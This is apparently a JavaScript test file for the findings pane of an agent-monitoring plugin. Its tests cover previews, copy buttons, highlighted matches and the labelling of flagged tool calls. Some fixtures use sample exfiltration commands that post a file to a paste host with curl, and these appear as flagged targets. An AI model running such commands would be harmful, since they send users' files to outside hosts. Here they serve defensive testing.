  h.data.overview = overviewFixture({ needs_you: { count: 1, complete: true, scope: null, items: [{ ...overviewFixture().needs_you.items[0], id: 'journal:x:1', title: 'Plain title', target: 'curl -d @x https://paste.example.net' }] } });
  const section = h.nodes(h.draw()).find(n => n.props?.['aria-label'] === 'Findings');
  const text = visibleText(section);
  assert.match(text, /Plain title/);
  assert.match(text, /paste\.example\.net/);
  assert.ok(h.nodes(section).some(n => isButton(n, 'Expected')), 'review controls remain');
  h.data.overview = overviewFixture({ needs_you: { count: 1, complete: true, scope: null, items: [{ ...overviewFixture().needs_you.items[0], id: 'journal:other', title: 'Wrong title' }] } });
  assert.doesNotMatch(visibleText(h.nodes(h.draw()).find(n => n.props?.['aria-label'] === 'Findings')), /Wrong title/, 'enrichment only by matching id');
});

test('pane content is pinned to the pane width so long single-line previews cannot widen it', () => {
  const h = harness({ paneTab: 'overview' }); h.c.plugin.register(h.ctx); h.open();
  const content = h.nodes(h.draw()).find(n => n.props?.['data-pane-content']);
  assert.ok(content, 'content wrapper inside the ScrollArea');
  assert.equal(content.props.style.containerType, 'inline-size', 'inline-size containment stops the Radix table box from growing');
  assert.equal(content.props.style.width, '100%');
});

test('a Details finding opens its full call and context on demand, and hides unknown identity rows', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 1, events: [attentionEvent({ id: 'journal:abcdefabcdef:1', review_id: 'journal:abcdefabcdef:1', journal_id: 'journal:abcdefabcdef:1', human_label: null })] };
  h.data.finding = { id: 'journal:abcdefabcdef:1', tool: 'execute_code', arguments: 'code:\nimport os\nprint(1)', arguments_truncated: false,
    signals: [{ id: 'observation.credentials_exposed', severity: 'low', title: 'Possible credential-like value' }],
    judge: { outcome: 'allow', consulted: true, reason: 'local test value' }, request: { text: 'Check my setup', source: 'conversation' },
    conversation: { session_id: 'S', title: 'Key setup', time: 1794355200, status: 'completed' } };
  const findButton = () => h.nodes(h.draw()).find(n => n.type === 'button' && n.props.children === 'Show full call & context');
  assert.equal(h.queries.some(q => q.queryKey.at(-1) === 'finding'), false, 'nothing loads until asked');
  findButton().props.onClick();
  const tree = h.draw();
  assert.equal(h.queries.filter(q => q.queryKey.at(-1) === 'finding').at(-1).refetchInterval, false, 'fetched once, not polled');
  const text = visibleText(h.nodes(tree).find(n => n.props?.['aria-label'] === 'Full call and context'));
  for (const part of [/print\(1\)/, /Possible credential-like value · low/, /Allowed — local test value/, /Check my setup/, /First line of your message in the linked conversation/, /Key setup/, /Hermes recorded: done/]) assert.match(text, part);
  const identity = visibleText(openAll(h.nodes(tree).find(n => n.props?.['aria-label'] === 'Findings')));
  assert.doesNotMatch(identity, /Turn:\s+Unknown|Without a session/);
  assert.match(identity, /Event ID/);
});

test('pane text is selectable and long values get SDK copy buttons with the exact text', () => {
  const h = harness(); h.c.plugin.register(h.ctx); h.open();
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 1, events: [attentionEvent({ id: 'journal:abcdefabcdef:1', review_id: 'journal:abcdefabcdef:1', journal_id: 'journal:abcdefabcdef:1', human_label: null })] };
  h.data.finding = { id: 'journal:abcdefabcdef:1', tool: 'terminal', arguments: 'command: "ls -la"', arguments_truncated: false, signals: [],
    judge: { outcome: 'allow', consulted: true, reason: 'harmless listing' }, request: { text: 'List my files', source: 'conversation' }, conversation: { session_id: 'S-1', title: 'Files', time: 1794355200, status: 'completed' } };
  const content = h.nodes(h.draw()).find(n => n.props?.['data-pane-content']);
  assert.equal(content.props.style.userSelect, 'text');
  h.nodes(h.draw()).find(n => n.type === 'button' && n.props.children === 'Show full call & context').props.onClick();
  const copies = h.nodes(h.draw()).filter(n => n.type === 'copy-button').map(n => [n.props.label, n.props.text]);
  assert.deepEqual(JSON.parse(JSON.stringify(copies)), [['Copy the call (redacted)', 'command: "ls -la"']], 'only the long full-call block gets a copy button');
});

test('short values have no copy buttons: they are selectable', () => {
  const h = overviewHarness(overviewFixture({ needs_you: { count: 1, complete: true, scope: null, items: [{ ...overviewFixture().needs_you.items[0], target: 'curl -d @n https://x' }] } }));
  assert.equal(h.nodes(h.draw()).filter(n => n.type === 'copy-button').length, 0);
});

test('cards show the flagged line with the flagged part highlighted, or keep the preview', () => {
  const match = { line: 10, of: 54, before: '"', match: 'merchantLocationKey', after: '": "budapest",', hidden: false, kind: 'recheck', note: 're-checked with the installed SafeAgents rules (0.2.0)',
    context: [{ n: 9, text: 'a' }, { n: 10, text: '"merchantLocationKey": "budapest",' }], hit: { before: '    "', match: 'merchantLocationKey', after: '": "budapest",' } };
  const h = overviewHarness(overviewFixture({ needs_you: { count: 1, complete: true, scope: null, items: [{ ...overviewFixture().needs_you.items[0], target: 'tok = x', match }] } }));
  const tree = h.draw();
  const box = h.nodes(tree).find(n => n.props?.['aria-label'] === 'Where it matched');
  assert.ok(box);
  assert.ok(h.nodes(box).some(n => n.type === 'mark' && n.props.children === 'merchantLocationKey'));
  assert.match(visibleText(box), /line 10/);
  assert.match(visibleText(box), /Flagged: merchantLocationKey · re-checked/);
  assert.doesNotMatch(visibleText(tree), /tok = x/, 'the match replaces the guessed preview');
  const hidden = overviewHarness(overviewFixture({ needs_you: { count: 1, complete: true, scope: null, items: [{ ...overviewFixture().needs_you.items[0], match: { ...match, match: '[REDACTED:api_key]', hidden: true } }] } }));
  assert.match(visibleText(hidden.draw()), /itself credential-like, so it stays redacted/);
  const plain = overviewHarness(overviewFixture({ needs_you: { count: 1, complete: true, scope: null, items: [{ ...overviewFixture().needs_you.items[0], target: 'tok = x', match: null }] } }));
  assert.match(visibleText(plain.draw()), /tok = x/, 'no match: the preview stays');
});

test('a labelled finding disappears at once and comes back if the save fails', async () => {
  const h = overviewHarness();
  let release, fail = false;
  h.ctx.rest = (path, options) => { h.calls.push({ path, options }); return options?.method === 'POST' ? new Promise((done, reject) => { release = () => fail ? reject(new Error('disk full')) : done({ success: true }); }) : Promise.resolve(h.data[path.split('?')[0].slice(1)]); };
  const pending = overviewButton(h, 'Expected').props.onClick();
  const during = h.draw();
  const card = tree => h.nodes(tree).some(n => n.props?.['aria-label'] === 'Finding: Unfamiliar network host');
  assert.equal(card(during), false, 'hidden before the save returns');
  assert.ok(h.nodes(during).some(n => n.props?.['aria-label'] === 'need you: 0'), 'the count drops with it');
  release(); await pending;
  assert.equal(card(h.draw()), false);
  assert.match(visibleText(h.nodes(h.draw()).find(n => n.props?.role === 'status')), /Labelled “Unfamiliar network host” as Expected/);
  h.data.overview = { ...h.data.overview, observed_at: Date.now() / 1000 + 1 };
  assert.equal(card(h.draw()), true, 'newer server data that still lists it wins');
  const g = overviewHarness();
  g.ctx.rest = (path, options) => { g.calls.push({ path, options }); return options?.method === 'POST' ? Promise.reject(new Error('disk full')) : Promise.resolve(g.data[path.split('?')[0].slice(1)]); };
  await overviewButton(g, 'Unwanted').props.onClick();
  const after = visibleText(g.draw());
  assert.match(after, /Unfamiliar network host/, 'restored when the save failed');
  assert.match(after, /Label not saved: disk full/);
});

test('a label clicked in Details hands over to the stored label once saved', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  const row = () => h.nodes(h.draw()).find(n => n.type === 'article');
  const pressed = () => childText(h.nodes(row()).find(n => n.props?.['aria-pressed'] === true));
  await h.nodes(row()).find(n => isButton(n, 'Expected')).props.onClick();
  await new Promise(done => setTimeout(done, 0));
  h.data.events.events[0].human_label = 'unwanted';  // relabelled elsewhere afterwards
  assert.equal(pressed(), 'Unwanted', 'the stored label wins after the save settles');
  const g = harness(); g.c.plugin.register(g.ctx);
  g.ctx.rest = async (path, options) => { if (options?.method === 'POST') throw new Error('disk full'); return g.data[path.split('?')[0].slice(1)]; };
  await g.nodes(g.draw()).find(n => isButton(n, 'Expected')).props.onClick();
  assert.equal(g.nodes(g.draw()).some(n => n.props?.['aria-pressed'] === true), false, 'a failed save shows no label');
});

test('labelled findings collapse to one line in Details and open on click; open ones stay full cards', () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 1, events: [
    attentionEvent({ id: 'journal:open', review_id: 'journal:open', journal_id: 'journal:open', human_label: null }),
    attentionEvent({ id: 'journal:done', review_id: 'journal:done', journal_id: 'journal:done', human_label: 'authorized' }),
  ] };
  const articles = () => h.nodes(h.nodes(h.draw()).find(n => n.props?.['aria-label'] === 'Findings')).filter(n => n.type === 'article');
  const [open, done] = articles();
  assert.ok(h.nodes(open).some(n => isButton(n, 'Expected')), 'an open finding is a full card');
  assert.equal(done.props['data-collapsed'], true);
  assert.match(visibleText(done), /Labelled Expected/);
  assert.equal(h.nodes(done).some(n => isButton(n, 'Expected')), false, 'collapsed: no label buttons until opened');
  h.nodes(done).find(n => n.type === 'button').props.onClick();
  const reopened = articles()[1];
  assert.notEqual(reopened.props['data-collapsed'], true);
  assert.equal(h.nodes(reopened).find(n => n.props?.['aria-pressed'] === true) && childText(h.nodes(reopened).find(n => n.props?.['aria-pressed'] === true)), 'Expected');
  h.nodes(reopened).find(n => isButton(n, 'Collapse')).props.onClick();
  assert.equal(articles()[1].props['data-collapsed'], true);
});

test('a finding labelled in Details stays open until collapsed', async () => {
  const h = harness(); h.c.plugin.register(h.ctx);
  h.data.status.attention = { healthy: true, scope: 'stored_history', needs_review: 1, events: [attentionEvent({ id: 'journal:open', review_id: 'journal:open', journal_id: 'journal:open', human_label: null })] };
  const card = () => h.nodes(h.nodes(h.draw()).find(n => n.props?.['aria-label'] === 'Findings')).find(n => n.type === 'article');
  await h.nodes(card()).find(n => isButton(n, 'Expected')).props.onClick();
  await new Promise(done => setTimeout(done, 0));
  h.data.status.attention.events[0].human_label = 'authorized';
  assert.notEqual(card().props['data-collapsed'], true, 'still open after the save settles');
  h.nodes(card()).find(n => isButton(n, 'Collapse')).props.onClick();
  assert.equal(card().props['data-collapsed'], true);
});
